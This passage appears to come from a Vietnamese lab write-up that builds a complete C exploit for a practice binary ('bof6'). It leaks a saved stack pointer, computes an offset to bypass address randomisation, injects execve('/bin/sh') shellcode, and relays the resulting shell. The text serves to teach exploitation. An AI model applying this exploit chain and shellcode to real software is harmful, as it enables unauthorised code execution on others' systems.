kết quả trên cho thấy, khi chương trình mục tiêu được thực thi - nó sẽ yêu cầu người dùng nhập vào trước một giá trị số nguyên để chuyển hướng sang các hàm tương ứng (cơ chế đã được dịch ngược tại [Hình 4.2a](#hinh-4-2-khamphasoquavoidecompilerghidra)), chính vì cơ chế này là động cơ khiến tôi không thể chêm tải trọng tại đây. Do đó, xây dựng cơ chế tự động điền tham số trong trường hợp này là việc vô cùng quan trọng và cần thiết vì chúng có thể mở ra cánh cửa cho cả một chuỗi khai thác. Để làm được điều đó tôi sẽ sử dụng: một vòng lặp vô hạn, ống truyền của tiến trình con gửi sang tiến trình cha, hàm `strstr()`, `write()` và `read()`.

```c
	//đọc và tự động điền tham số vào.
	char tmp[1024]; int n;
	while(1){
		n = read(pipe_to_parent[0], tmp, sizeof(tmp) - 1);
		if(n < 0){perror("[ERR] Failed reading: "); break;}
		tmp[n] = 0;
		if(strstr(tmp, "> ") != NULL)break;
	}
	n = write(pipe_to_child[1], "1\n", 2);
	if(n < 0){perror("[ERR] Failed sent argument 1 into the target program: "); return -1;}
	printf(GREEN "[+] Send '1' into the program target sucessfully\n" RESET);
```

**cơ chế hoạt động:** khởi tạo một mảng `tmp[1024]` để lưu tạm các chuỗi đọc được từ tiến trình con thông qua ống truyền `pipe_to_parent[0]`, gắn ký tự kết thúc vào cuối mảng để đảm bảo ngắt chuỗi - tránh lỗi rò rỉ tiềm ẩn, sau đó sử dụng hàm `strstr()` để tìm kiếm ký tự `"> "`, nếu phát hiện nó tồn tại và khớp với mẫu tương ứng thì sẽ thoát vòng lặp và ghi tham số `1` vào trong tùy chọn, sử dụng newline `\n` để xuống dòng tương ứng vơi nút enter. Vì thế, phần này đã hoàn tất việc tự động thêm tham số để chuyển hướng sang hàm có lỗi rò rỉ, nhưng hướng đi tiếp theo là việc tính toán, xác định địa chỉ mà tôi cần sử dụng trên ngăn xếp và lưu chúng vào bộ đệm, kỹ thuật này sẽ được trình bày tại mục `5.4`.

### 5.4 Cung cấp padding và lấy địa chỉ leak

Nối tiếp mục trước, khi cung cấp tham số vào bảng tùy chọn - chương trình sẽ chuyển hướng vào hàm `get_name()` có lỗi rò rỉ, nhờ đó mà mở nên cơ hội cung cấp padding và lấy được địa chỉ trên ngăn xếp. Tuy nhiên, tôi cần xác định phải lấy địa chỉ nào phù hợp nhất cho công đoạn khai thác, bằng cách phân tích và xác định các vùng nhớ trên ngăn xếp thông qua trình gỡ lỗi và tính toán, đối chiếu với độ lớn của bộ đệm trong hàm `get_name()`:

<a id="hinh-431-send6"></a>

<p align="center">
	<kbd>
	<img src="image/image6.png">
	</kbd>
</p>
<p align="center">
	<b>Hình 5.4a: cung cấp tải trọng gây rò rỉ lần 1.</b>
</p>

tôi đã cung cấp một tải trọng `1234567\n`, nó sẽ làm rò rỉ dữ liệu `\a` mà điều này lại thuộc quyền sở hữu của `0x7fffffffe3d8`. Tiếp theo để kiểm chứng, tôi sẽ cung cấp thêm một tải trọng có 16 byte chẳng hạn như `1234567890123456\n`:

<a id="hinh-431-send7"></a>

<p align="center">
	<kbd>
	<img src="image/image10.png">
	</kbd>
</p>
<p align="center">
	<b>Hình 5.4b: cung cấp tải trọng gây rò rỉ lần 2.</b>
</p>

kết quả cho thấy, khi thêm gấp đôi tải trọng so với ban đầu, vùng nhớ có địa chỉ cao hơn 16 byte lại là vùng bị rò rỉ, vì thế suy ra sơ đồ:

```

┌────────────────┐
| 0x7fffffffe3d0 |  \
├────────────────┤   } Hai vùng này bị ghi đè bởi padding 16byte
| 0x7fffffffe3d8 |  /
├────────────────┤
| 0x7fffffffe3e0 | <-- Do hai địa chỉ vùng nhớ đã bị ghi đè. Tại
└────────────────┘     đây, dữ liệu trong vùng nhớ này sẽ bị rò rỉ.

```

do đó, tôi kết luận rằng nếu cung cấp 8 byte đệm thì vùng nhớ có địa chỉ cao hơn khoảng 8 byte sẽ bị rò rỉ dữ liệu `0x7fffffffe3d0 + 8 = 0x7fffffffe3d8 (vùng rò rỉ)`, tương tự với 16 byte. Nhưng có một vấn đề, các địa chỉ của vùng nhớ trong ngăn xếp thuộc những địa chỉ không xác định nên xác suất rủi ro cao hơn, vì chúng được ngẫu nhiên hóa bởi cơ chế làm rối địa chỉ cũng như độ lệch (offset) giữa các địa chỉ trên ngăn xếp không cố định giữa các môi trường chạy khác nhau (chẳng hạn: biến môi trường, trình gỡ lỗi so với chạy thực tế, căn chỉnh ngăn xếp, ký tự kết thúc chuỗi), thậm chí có thể sai lệch byte thấp dẫn đến lỗi chương trình (SIGSEGV).

Do vấn đề ấy, tôi có một giả thuyết rằng trên ngăn xếp luôn lưu sẵn các con trỏ tới chính nó - điển hình nhất là Saved RBP (con trỏ khung ngăn xếp của hàm cha được push lên ngăn xếp khi gọi hàm con). Khi lấy được địa chỉ tại Saved RBP, tôi sẽ có được một địa chỉ ngăn xếp thực tế tại thời điểm chương trình đang chạy, từ đó tính ngược ra địa chỉ của bộ đệm hoặc địa chỉ trả về thông qua khoảng cách tương đối. (giả thuyết sẽ được khẳng định lại tại phần sau)

Khi xác định hướng đi, tôi tiến hành phân tích và tính toán tải trọng hợp lệ, đủ để gây rò rỉ được địa chỉ trong Saved RBP và đối chiếu với giới hạn của bộ đệm trong hàm xem chúng có hỗ trợ không:

<a id="hinh-431-send8"></a>

<p align="center">
	<kbd>
	<img src="image/image11.png">
	</kbd>
</p>
<p align="center">
	<b>Hình 5.4c: phân tích ngăn xếp và tính toán số lượng cho tải trọng.</b>
</p>

dựa vào kết quả, tôi đã xác định địa chỉ của saved RBP là `0x7fffffffe420`, để biết được khoảng cách giữa vùng nhớ hiện tại trên ngăn xếp mà RSP đang trỏ tới (đây là địa chỉ vùng đệm sau khi `read()` được gọi) đến vùng nhớ của saved RBP, tôi chỉ cần lấy hai địa chỉ trừ cho nhau để ra kết quả. Do đó, `0x7fffffffe420 - 0x7fffffffe3d0 = 80` tương đương `0x50` nếu chuyển sang hệ cơ số 16 và giá trị này đáp ứng vừa đủ sức chứa của bộ đệm tại hàm `get_name()` (đã được dịch ngược tại [Hình 4.2b](#hinh-4-2-khamphahamgetname)).

Khi đã có đủ dữ liệu cần thiết, bước tiếp theo tôi cần lập trình nên cơ chế cung cấp padding và lấy địa chỉ bị rò rỉ tại saved RBP:

```c
	int offset = 0x50;
	int len = strlen("What's your name?\n>\nHello \n"); /*tập hợp để đếm số
                                                          chuỗi output của
                                                          chương trình.*/
	printf("Len will clean: %d\n", len);

	//khởi tạo padding 'A'
	char buf[0x50+len];
	memset(buf, 'A', offset);

	n = write(pipe_to_child[1], buf, offset);
	if(n < 0){perror("[ERR] Failed sent padding 'A' into the target program: "); return -1;}
	printf(GREEN "[+] Sent %d byte 'A' into the program target sucessfully\n" RESET, offset);

	//đọc dọn dẹp 0x50 byte 'A'
	int total = 0;
	while(total < offset){
		n = read(pipe_to_parent[0], buf + total, sizeof(buf) - total - 1); 
        /*Bài học: khi read() đã đọc ký tự trong ống,
          nó sẽ không còn trong đấy nữa vì đã được đọc
          sang bộ đệm tạm. Giống máy hút.*/
		if(n <= 0) break;
		total += n;
	}

	printf(YELLOW "[+] Information (n = %d, total = %d)"
                   "of buffer after clean the pipe_to_parent: "
           RESET "'{", n,total);
	for(int a = 0; a < total; a++){
		printf("%c",buf[a]);
	}
	printf("'}\n");

	//đọc 6byte
	uint64_t byte_leak[8] = {0};
	n = read(pipe_to_parent[0], byte_leak, 6);
	if(n != 6){fprintf(stderr, "\n[ERR] Ko doc du 6 byte\n"); return -1;}

	//little endian lại thành một địa chỉ hoàn chỉnh của ngăn xếp.
	uint64_t stack_leak[8];
	memcpy(&stack_leak, byte_leak, 6);
	//*stack_leak -= 0x220; // target = leak - 0x220
	printf("[+] Parent stack variable: %p\n",(void *)&stack_leak);
	printf("[+] Stack leaked = 0x");
	/*Bài học: in địa chỉ đúng hay không tùy thuộc vào cách làm việc khi trích xuất mảng*/

	for(int po = 0; po < 8; po++){ //in địa chỉ
		printf("%lx",stack_leak[po]);
	}

	//...code

	//đọc và ghi tham số thứ 2
	while(1){
		n = read(pipe_to_parent[0], tmp, sizeof(tmp) - 1);
		if(n < 0){perror("[ERR] Failed reading: "); break;}
		tmp[n] = 0;
		if(strstr(tmp, "> ") != NULL) break;
	}

	n = write(pipe_to_child[1], "2\n", 2);
	if(n < 0){perror("[ERR] Failed sent argument 2 into the target program: "); return -1;}
	printf(GREEN "[+] Sent argument 2 into the target program sucessfully\n" RESET);
```

**Cơ chế hoạt động:** tạo padding có độ dài `0x50` byte với `memset()` và một biến đếm `len` với hàm đếm `strlen()` để có dữ liệu số ký tự mà tiến trình con trả về sau khi cung cấp tải trọng, nó có tác dụng tăng sức chứa của vùng nhớ đệm `buf` tương ứng phù hợp cho thuật toán dọn dẹp các chuỗi không cần thiết. Hai thành phần này liên kết với nhau, đầu tiên nó sẽ cung cấp tải trọng vào để đúng khoảng cách `0x50` đến saved RBP, song biến `len` sẽ được cung cấp chuỗi tương ứng đầu ra phản hồi của tiến tình con với chuỗi nhập vào thông qua ống, như thế dữ liệu được minh họa như sơ đồ:

```
> 1
What's your name?
> AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
Hello AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAp���
```

vai trò của biến `len` là chứa kết quả của chuỗi `"What's your name?\n>\nHello \n"`, nghĩa là chuỗi phản hồi từ tiến trình con truyền sang ống. Nó chỉ đảm nhiệm cho những ký tự có độ khác nhau (entropy) cần dọn dẹp. Liên hệ đến cơ chế dọn dẹp, chúng là một vòng lặp với điều kiện `total < offset`, trong đó có hàm đọc `read()` để khai thác hết dữ liệu trả về từ tiến trình con truyền sang ống `pipe_to_parent[0]` và lưu vào trong vùng nhớ đệm `buf`. Độ lớn của `buf` cần phải khai báo đúng và chính xác số lượng của mảng, nếu không sẽ trở thành nguyên nhân đủ để cho cả một chuỗi khai thác thất bại do đọc vượt mức cần thiết tại chuỗi trả về.

Khi quá trình dọn dẹp (lưu hết chuỗi trả về không cần thiết vào mảng `buf`) hoàn tất, trong ống chỉ còn 6 byte và đó chính là các dữ liệu đã bị rò rỉ tại vùng nhớ saved RBP trên ngăn xếp, lúc này mới có thể đọc và lưu dữ liệu này. Với cơ chế thực hiện đọc, chúng khai báo một vùng nhớ đệm có 8 byte `byte_leak[8] = {0}` và mặc định chúng chứa `0`, song hàm đọc `read()` sẽ thực hiện khai thác 6 byte rò rỉ từ tiến trình con thông qua ống `pipe_to_parent[0]` vào vùng đệm ấy, nếu giá trị khác `6` thì in lỗi và truyền tiếp tham số 2 vào chương trình mục tiêu. Do đó, nếu quá trình này hoàn tất, sẽ đủ yêu cầu cho việc tính toán địa chỉ thật để vượt qua cơ chế làm rối địa chỉ.

### 5.5 Tính toán địa chỉ và gia công tải trọng khai thác

Để tính toán được địa chỉ gốc sau khi bị làm rối, tôi cần phải biết khoảng cách tĩnh bên trong ngăn xếp, để biết được điều đó tôi dựa vào phương trình:

```
address_leaked - offset = address
```

với lý thuyết tìm x, cũng như `offset` đứng sau dấu trừ, nên có thể biến đổi chúng thành:

```
address_leaked - address = offset
```

**Trong đó:**
- `address_leaked`: địa chỉ đã rò rỉ, trường hợp này là kết quả 6 byte sau khi cung cấp tải trọng vào hàm `get_name()` có lỗi vượt biên vùng nhớ đệm.
- `address`: địa chỉ khi gỡ lỗi, trường hợp này thuộc về ngăn xếp. Vì khi địa chỉ bị rò rỉ, chương trình khai thác có hành vi và tái chế lại theo little endian nhắm đến ngăn xếp. Nên phải lấy địa chỉ đúng với môi trường tương ứng với dữ liệu bị rò rỉ.
- `offset`: đây là khoảng cách tĩnh.

Vì thế, tôi đã nội suy nên phương trình tính được khoảng cách, bước tiếp theo cần xác định địa chỉ `address` trong ngăn xếp cho việc tính toán. Để xác định được `address`, tôi sẽ gỡ lỗi trong hàm `get_wish()` sau khi gọi `read()`, lấy hiệu địa chỉ bộ đệm và dữ liệu rò rỉ thì có thể suy ra khoảng cách tĩnh giữa chúng, vì khi cung cấp tải trọng khai thác, vị trí shellcode nằm ngay vùng đầu của bộ đệm - nên truy cập vào vùng ấy sẽ tạo cơ hội cho việc thực thi cao hơn.

Để làm được điều đó, tôi cần chêm cơ chế gửi tín hiệu dừng trước khi tiến trình con kịp gọi hàm `execl()`, bởi vì chúng tạo thời gian cho trình gỡ lỗi, đồng thời cần phải sử dụng trước đoạn mã để phục vụ cho công việc này:

```c
#define _GNU_SOURCE
#include <stdio.h>
#include <string.h>
#include <unistd.h>
#include <signal.h>
#include <stdint.h>
#include <sys/wait.h>

#define RESET   "\033[0m"
#define YELLOW     "\033[33m"
#define GREEN 	"\033[92m"

int main(void){

	int pipe_to_child[2]; //khởi tạo hai ống pipe.
	int pipe_to_parent[2];

	pipe(pipe_to_child);
	pipe(pipe_to_parent);

	pid_t process = fork(); //khởi tạo tiến trình.
	printf("[+] Process %d has been created\n", process);

	if(process == 0){
		//child
		close(pipe_to_child[1]);
		close(pipe_to_parent[0]);

		dup2(pipe_to_child[0], 0);
		dup2(pipe_to_parent[1], 1);

		close(pipe_to_child[0]);
		close(pipe_to_parent[1]);

		raise(SIGSTOP);		 //Chêm hàm này vào để gửi SIGSTOP cho gỡ lỗi.

		execl("./bof6", "./bof6", (char*)NULL);
	}

	close(pipe_to_child[0]);
	close(pipe_to_parent[1]);

	printf("[*] PID process: %d\n", process);

	//đọc và tự động điền tham số vào.
	int offset = 0x50;
	char tmp[1024]; int n;
	while(1){
		n = read(pipe_to_parent[0], tmp, sizeof(tmp) - 1);
		if(n < 0){perror("[ERR] Failed reading: "); break;}
		tmp[n] = 0;
		if(strstr(tmp, "> ") != NULL)break;
	}
	n = write(pipe_to_child[1], "1\n", 2);
	if(n < 0){perror("[ERR] Failed sent argument 1 into the target program: "); return -1;}
	printf(GREEN "[+] Send '1' into the program target sucessfully\n" RESET);

	int len = strlen("What's your name?\n>\nHello \n"); /*tập hợp để đếm số
                                                          chuỗi output của
                                                          chương trình.*/
	printf("Len will clean: %d\n", len);

	//khởi tạo padding 'A'
	char buf[0x50+len];
	memset(buf, 'A', offset);

	n = write(pipe_to_child[1], buf, offset);
	if(n < 0){perror("[ERR] Failed sent padding 'A' into the target program: "); return -1;}
	printf(GREEN "[+] Sent %d byte 'A' into the program target sucessfully\n" RESET, offset);

	//đọc dọn dẹp 0x50 byte 'A'
	int total = 0;
	while(total < offset){
		n = read(pipe_to_parent[0], buf + total, sizeof(buf) - total - 1); 
		if(n <= 0) break;
		total += n;
	}

	printf(YELLOW "[+] Information (n = %d, total = %d)"
                   "of buffer after clean the pipe_to_parent: "
           RESET "'{", n,total);
	for(int a = 0; a < total; a++){
		printf("%c",buf[a]);
	}
	printf("'}\n");

	//đọc 6byte
	uint64_t byte_leak[8] = {0};
	n = read(pipe_to_parent[0], byte_leak, 6);
	if(n != 6){fprintf(stderr, "\n[ERR] Ko doc du 6 byte\n"); return -1;}

	//little endian lại thành một địa chỉ hoàn chỉnh của ngăn xếp.
	uint64_t stack_leak[8];
	memcpy(&stack_leak, byte_leak, 6);

	printf("[+] Parent stack variable: %p\n",(void *)&stack_leak);
	printf("[+] Stack leaked = 0x");
	/*Bài học: in địa chỉ đúng hay không tùy thuộc vào cách làm việc khi trích xuất mảng*/

	for(int po = 0; po < 8; po++){ //in địa chỉ
		printf("%lx",stack_leak[po]);
	}

	//đọc và ghi tham số thứ 2
	while(1){
		n = read(pipe_to_parent[0], tmp, sizeof(tmp) - 1);
		if(n < 0){perror("[ERR] Failed reading: "); break;}
		tmp[n] = 0;
		if(strstr(tmp, "> ") != NULL) break;
	}

	n = write(pipe_to_child[1], "2\n", 2);
	if(n < 0){perror("[ERR] Failed sent argument 2 into the target program: "); return -1;}
	printf(GREEN "[+] Sent argument 2 into the target program sucessfully\n" RESET);

	close(pipe_to_child[1]);
	close(pipe_to_parent[0]);
	waitpid(process, NULL, 0); //nếu debug thì đây là quan trọng, nếu không thu hồi thì sẽ gây SIGHUP trên GDB

	return 0;
}
```

sau khi biên dịch và chạy đoạn mã, tôi sử dụng mã định danh tiến trình (PID) để gỡ lỗi chương trình thực tại

<table>
<tr>
<td>
<a id="hinh-55-1"></a>

<p align="center">
	<kbd>
	<img src="image/image12.png">
	</kbd>
</p>
<p align="center">
	<b>Hình 5.5a: mã định danh tiến trình sau khi chạy mã.</b>
</p>
</td>
<td>
<a id="hinh-55-2"></a>

<p align="center">
	<kbd>
	<img src="image/image13.png">
	</kbd>
</p>
<p align="center">
	<b>Hình 5.5b: gỡ lỗi chương trình mục tiêu với mã định danh.</b>
</p>
</td>
</tr>
</table>

tiếp theo, tôi thực hiện cấu hình trình gỡ lỗi có khả năng theo dõi và dừng ngay khoảng khắc khi hàm `execl()` được thực thi với lệnh:

```
> set follow-exec-mode new
> catch exec
```

đây là hai lệnh quan trọng, vì chúng giúp chương trình gỡ lỗi có thể dừng khi tiến trình con đã được chuyển sang hình ảnh mới, nếu không nó sẽ thực thi đến hết chương trình mục tiêu. Sau khi cấu hình, tôi dùng `c` để tiếp tục đến khi thấy trình gỡ lỗi đã được chuyển sang chương trình mới.

<a id="hinh-55-3"></a>

<p align="center">
	<kbd>
	<img src="image/image14.png">
	</kbd>
</p>
<p align="center">
	<b>Hình 5.5c: khoảnh khắc tình gỡ lỗi chuyển sang chương trình mới.</b>
</p>

lúc này, tôi có thể: trích xuất hợp ngữ (`disas get_wish`), đặt điểm dừng (`break`) ngay tại hàm `read()`. Sau quá trình đó, tôi tiếp tục với lệnh `c`.

<a id="hinh-55-4"></a>

<p align="center">
	<kbd>
	<img src="image/image15.png">
	</kbd>
</p>
<p align="center">
	<b>Hình 5.5d: trình gỡ lỗi dừng tại read().</b>
</p>

Kết quả trên cho thấy, địa chỉ vùng đệm đã được hiển thị là `0x7ffdcdb0ed00`, cùng với đó mã của tôi cũng đã hiển thị dữ liệu rò rỉ:

<a id="hinh-55-5"></a>

<p align="center">
	<kbd>
	<img src="image/image16.png">
	</kbd>
</p>
<p align="center">
	<b>Hình 5.5e: chương trình đã bị rò rỉ dữ liệu.</b>
</p>

do đó, để tính được khoảng cách tĩnh, tôi thu thập 6 byte đầu của dữ liệu rò rỉ là `0x7ffdcdb0ef20` trừ với địa chỉ vùng đệm, vì kiến trúc x86_64 phổ biến ánh xạ không gian địa chỉ ảo 48-bit, còn 16 bit cao (2 byte trên cùng) là bản sao dấu của bit 47. Với stack ở user-space trên Linux, 2 byte đó luôn là `0x0000` (còn kernel-space thường là `0xffff`). Từ đó suy ra:

<a id="hinh-55-6"></a>

<p align="center">
	<kbd>
	<img src="image/image17.png">
	</kbd>
</p>
<p align="center">
	<b>Hình 5.5f: tính khoảng cách tĩnh.</b>
</p>

kết quả là `0x220`, đây chính là khoảng cách mà tôi cần tìm. Khi đã sỡ hữu nó, tôi có thể gia công tải trọng khai thác theo lý thuyết tại mục [3.3](#33-cấu-trúc-chuỗi-của-ret2shellcode-trong-trường-hợp-này) và sơ đồ phân tích ngăn xếp tại mục [5.1](#51-phân-tích-và-gia-công-mô-hình-ngăn-xếp), từ đó suy ra:

```c
	//little endian lại thành một địa chỉ hoàn chỉnh của ngăn xếp.
	uint64_t stack_leak[8];
	memcpy(&stack_leak, byte_leak, 6);

	*stack_leak -= 0x220; // hiệu của dữ liệu rò rỉ và khoảng cách tĩnh

	printf("[+] Parent stack variable: %p\n",(void *)&stack_leak);
	printf("[+] Stack leaked = 0x");

	for(int po = 0; po < 8; po++){ //in địa chỉ
		printf("%lx",stack_leak[po]);
	}
	//khởi tạo tải trọng khai thác
	char payload[1000];
	int offset_padding = 520; // padding đến return address 512 + 8 = 520
	int off = 0;
	
	printf("\n[+] offset_padding = %d, sizeof shellcode = %d\n",offset_padding, sizeof(shellcode));
	memcpy(payload, shellcode, sizeof(shellcode)); // shellcode
	off += sizeof(shellcode);

	memset(payload + sizeof(shellcode), 0, offset_padding); //padding 0
	off += offset_padding;

	memcpy(payload + offset_padding, &stack_leak, 8); //địa chỉ stack leak.
	off += 8;

	printf(YELLOW "[+] Payload has been created: " RESET, payload);
	for(int i = 0; i < off; i++){
		printf("%c",payload[i]);
	}
	printf("\n");

	//đọc và ghi tham số thứ 2
	while(1){
		n = read(pipe_to_parent[0], tmp, sizeof(tmp) - 1);
		if(n < 0){perror("[ERR] Failed reading: "); break;}
		tmp[n] = 0;
		if(strstr(tmp, "> ") != NULL) break;
	}

	n = write(pipe_to_child[1], "2\n", 2);
	if(n < 0){perror("[ERR] Failed sent argument 2 into the target program: "); return -1;}
	printf(GREEN "[+] Sent argument 2 into the target program sucessfully\n" RESET);
```

tôi đã thêm cơ chế tính toán hiệu của dữ liệu bị rò rỉ và khoảng cách tĩnh để vượt qua cơ chế làm rối địa chỉ cho mỗi lần chạy. Về 520 byte, nghĩa là kích thước vùng đệm lúc đầu của hàm `get_wish()` là 512 byte, để có số ký tự đệm đến địa chỉ trả về thông thường nằm tại `RBP+8` trên khung ngăn xếp, cần phải lấy tổng của kích thước đệm và vị trí của địa chỉ trả về suy ra `512 + 8 = 520`. Như thế, phần gia công đã hoàn tất, tôi có thể gửi tải trọng khai thác và điều khiển thông qua giao tiếp hai chiều giữa tiến trình con và cha, điều này sẽ được trình bày tại mục `5.6`.

### 5.6 Gửi payload và khởi tạo bidirectional I/O relay giao tiếp với chương trình mục tiêu

Khi đã có cơ chế gia công tải trọng khai thác, bước cuối cùng là gửi chúng đi đến chương trình mục tiêu và tạo một cơ chế giao tiếp hai chiều để nhận và gửi lệnh. Để làm được việc đó, tôi sẽ sử dụng các hàm khởi tạo quan trọng cho điều khiển: `FD_ZERO()`, `FD_SET()`, `sellect()`:

```c
	//gửi payload
	n = write(pipe_to_child[1], payload, off);
	if(n < 0){perror("[ERR] Failed sent payload into the target program: "); return -1;}
	printf(GREEN "[+] Sent payload into the target program sucessfully\n" RESET);

	printf("\n=====================================\n\n");

	//Điều khiển hai chiều

	fd_set fds;
	char temp2[1000];

	while(1){
		FD_ZERO(&fds);
		FD_SET(0, &fds);
		FD_SET(pipe_to_parent[0], &fds);
		if(select(pipe_to_parent[0] + 1, &fds, NULL, NULL, NULL) < 0)break;

		if(FD_ISSET(0, &fds)){
			n = read(0,temp2, sizeof(temp2));
			if(n < 0)break;
			write(pipe_to_child[1], temp2, n);
		}
		if(FD_ISSET(pipe_to_parent[0], &fds)){
			n = read(pipe_to_parent[0], temp2, sizeof(temp2));
			if(n < 0)break;
			write(1, temp2, n);
		}
	}

	close(pipe_to_child[1]);
	close(pipe_to_parent[0]);
	waitpid(process, NULL, 0); //thu hồi, nếu không thì sẽ gây SIGHUP trên GDB khi debug.
```

**cơ chế hoạt động:** `fd_set` khởi tạo một biến `fds` có khả năng lưu trữ một tập hợp các bộ mô tả tệp (file descriptor) mà chương trình muốn theo dõi, song với việc khởi tạo một biến `temp2` cho mục đích chứa dữ liệu trả về và gửi đi. Khi khởi tạo các cơ chế `FD`, hàm `select()` tiến hành lựa chọn các bộ mô tả tệp có khả năng đọc-ghi để thực hiện cho việc giao tiếp, cơ chế truyền dữ liệu được cấu thành 2 điều kiện, dữ liệu từ cha truyền sang con và ngược lại thông qua đường ống.

Như thế, tôi đã hoàn tất công đoạn gia công, bước tiếp theo sẽ lắp ráp các mảnh rời rạc lại thành một chương trình khai thác hoàn chỉnh - có thể chạy được tại mục `5.7`.

### 5.7 Lắp ráp thành mã khai thác hoàn chỉnh

Khi đã có các mảnh rời rạc, tôi sẽ xắp sếp lại thành chương trình hoàn chỉnh sau:

```c
#define _GNU_SOURCE
#include <stdio.h>
#include <string.h>
#include <unistd.h>
#include <sys/select.h>
#include <sys/types.h>
#include <signal.h>
#include <stdint.h>
#include <sys/wait.h>

#define RESET   "\033[0m"
#define YELLOW     "\033[33m"
#define GREEN 	"\033[92m"

int main(void){
	printf("\n\n=====================================\n");
	unsigned char shellcode[]={"\x48\xbb\x2f\x62\x69\x6e\x2f\x73\x68\x00\x53\x48\x89\xe7\x48\x31\xf6\x48\x31\xd2\x48\xc7\xc0\x3b\x00\x00\x00\x0f\x05"};

	int offset = 0x50;
	int pipe_to_child[2];
	int pipe_to_parent[2];

	pipe(pipe_to_child);
	pipe(pipe_to_parent);

	pid_t process = fork();
	printf("[+] Process %d has been created\n", process);

	if(process == 0){
		//child
		close(pipe_to_child[1]);
		close(pipe_to_parent[0]);

		dup2(pipe_to_child[0], 0);
		dup2(pipe_to_parent[1], 1);

		close(pipe_to_child[0]);
		close(pipe_to_parent[1]);

		execl("./bof6", "./bof6", (char*)NULL);
	}

	close(pipe_to_child[0]);
	close(pipe_to_parent[1]);

	printf("[*] PID process: %d\n", process);

	//đọc và tự động điền tham số vào.
	char tmp[1024]; int n;
	while(1){
		n = read(pipe_to_parent[0], tmp, sizeof(tmp) - 1);
		if(n < 0){perror("[ERR] Failed reading: "); break;}
		tmp[n] = 0;
		if(strstr(tmp, "> ") != NULL)break;
	}
	n = write(pipe_to_child[1], "1\n", 2);
	if(n < 0){perror("[ERR] Failed sent argument 1 into the target program: "); return -1;}
	printf(GREEN "[+] Send '1' into the program target sucessfully\n" RESET);

	int len = strlen("What's your name?\n>\nHello \n"); //tập hợp để đếm số chuỗi output của chương trình.
	printf("Len will clean: %d\n", len);

	//khởi tạo padding 'A'
	char buf[0x50+len];
	memset(buf, 'A', offset);

	n = write(pipe_to_child[1], buf, offset);
	if(n < 0){perror("[ERR] Failed sent padding 'A' into the target program: "); return -1;}
	printf(GREEN "[+] Sent %d byte 'A' into the program target sucessfully\n" RESET, offset);

	//đọc dọn dẹp 0x50 byte 'A'
	int total = 0;
	while(total < offset){
		n = read(pipe_to_parent[0], buf + total, sizeof(buf) - total - 1);
		if(n <= 0) break;
		total += n;
	}

	printf(YELLOW "[+] Information (n = %d, total = %d) of buffer after clean the pipe_to_parent: " RESET "'{", n,total);
	for(int a = 0; a < total; a++){
		printf("%c",buf[a]);
	}
	printf("'}\n");

	//đọc 6byte
	uint64_t byte_leak[8] = {0};
	n = read(pipe_to_parent[0], byte_leak, 6);
	if(n != 6){fprintf(stderr, "\n[ERR] Ko doc du 6 byte\n"); return -1;}

	//little endian lại thành một địa chỉ hoàn chỉnh của ngăn xếp.
	uint64_t stack_leak[8];
	memcpy(&stack_leak, byte_leak, 6);
	*stack_leak -= 0x220; // target = leak - 0x220
	printf("[+] Parent stack variable: %p\n",(void *)&stack_leak);
	printf("[+] Stack leaked = 0x");
	
	for(int po = 0; po < 8; po++){ //in địa chỉ
		printf("%lx",stack_leak[po]);
	}
	//khởi tạo tải trọng khai thác
	char payload[1000];
	int offset_padding = 520;
	int off = 0;
	
	printf("\n[+] offset_padding = %d, sizeof shellcode = %d\n",offset_padding, sizeof(shellcode));
	memcpy(payload, shellcode, sizeof(shellcode)); // shellcode
	off += sizeof(shellcode);

	memset(payload + sizeof(shellcode), 0, offset_padding); //padding 0
	off += offset_padding;

	memcpy(payload + offset_padding, &stack_leak, 8); //địa chỉ stack leak.
	off += 8;

	printf(YELLOW "[+] Payload has been created: " RESET, payload);
	for(int i = 0; i < off; i++){
		printf("%c",payload[i]);
	}
	printf("\n");

	//đọc và ghi tham số thứ 2
	while(1){
		n = read(pipe_to_parent[0], tmp, sizeof(tmp) - 1);
		if(n < 0){perror("[ERR] Failed reading: "); break;}
		tmp[n] = 0;
		if(strstr(tmp, "> ") != NULL) break;
	}

	n = write(pipe_to_child[1], "2\n", 2);
	if(n < 0){perror("[ERR] Failed sent argument 2 into the target program: "); return -1;}
	printf(GREEN "[+] Sent argument 2 into the target program sucessfully\n" RESET);

	//gửi payload
	n = write(pipe_to_child[1], payload, off);
	if(n < 0){perror("[ERR] Failed sent payload into the target program: "); return -1;}
	printf(GREEN "[+] Sent payload into the target program sucessfully\n" RESET);

	printf("\n=====================================\n\n");

	//Điều khiển hai chiều

	fd_set fds;
	char temp2[1000];

	while(1){
		FD_ZERO(&fds);
		FD_SET(0, &fds);
		FD_SET(pipe_to_parent[0], &fds);
		if(select(pipe_to_parent[0] + 1, &fds, NULL, NULL, NULL) < 0)break;

		if(FD_ISSET(0, &fds)){
			n = read(0,temp2, sizeof(temp2));
			if(n < 0)break;
			write(pipe_to_child[1], temp2, n);
		}
		if(FD_ISSET(pipe_to_parent[0], &fds)){
			n = read(pipe_to_parent[0], temp2, sizeof(temp2));
			if(n < 0)break;
			write(1, temp2, n);
		}
	}

	close(pipe_to_child[1]);
	close(pipe_to_parent[0]);
	waitpid(process, NULL, 0);

	return 0;
}
```

Do đó, phần gia công đã hoàn tất. Bước tiếp theo, tôi cần thực nghiệm và kiểm chứng nó có đạt yêu cầu/kỳ vọng hay không, điều này sẽ được trình bày tại chương 6.

## 6.Thực nghiệm và kiểm chứng
### 6.1 Mục tiêu kiểm chứng

Sau khi hoàn thành đoạn mã khai thác, tôi cần kiểm chứng những yêu cầu sau:
- Nó có hoạt động có đúng theo kỳ vọng của tôi không?
  + Khoảng cách tĩnh được tính toán có chính xác không?
  + Địa chỉ trả về tại khung ngăn xếp có bị ghi đè bởi địa chỉ trỏ đến shellcode?
  + Shellcode có hoạt động ổn định khi bắt đầu khởi chạy?
  + Nó có đúng như giả thuyết tại mục [3.2](#32-vì-sao-bài-này-lại-cần-đến-việc-leak-địa-chỉ-của-ngăn-xếp) trình bày không?
  + Giao tiếp hai chiều có hoạt động ổn định không?

### 6.2 Điều kiện và tiêu chí đánh giá

Điều kiện cố định để có một kết quả tương đương và chính xác bao gồm:
+ chương trình nhị phân phải đảm bảo đúng tính xác minh bằng sha256sum.
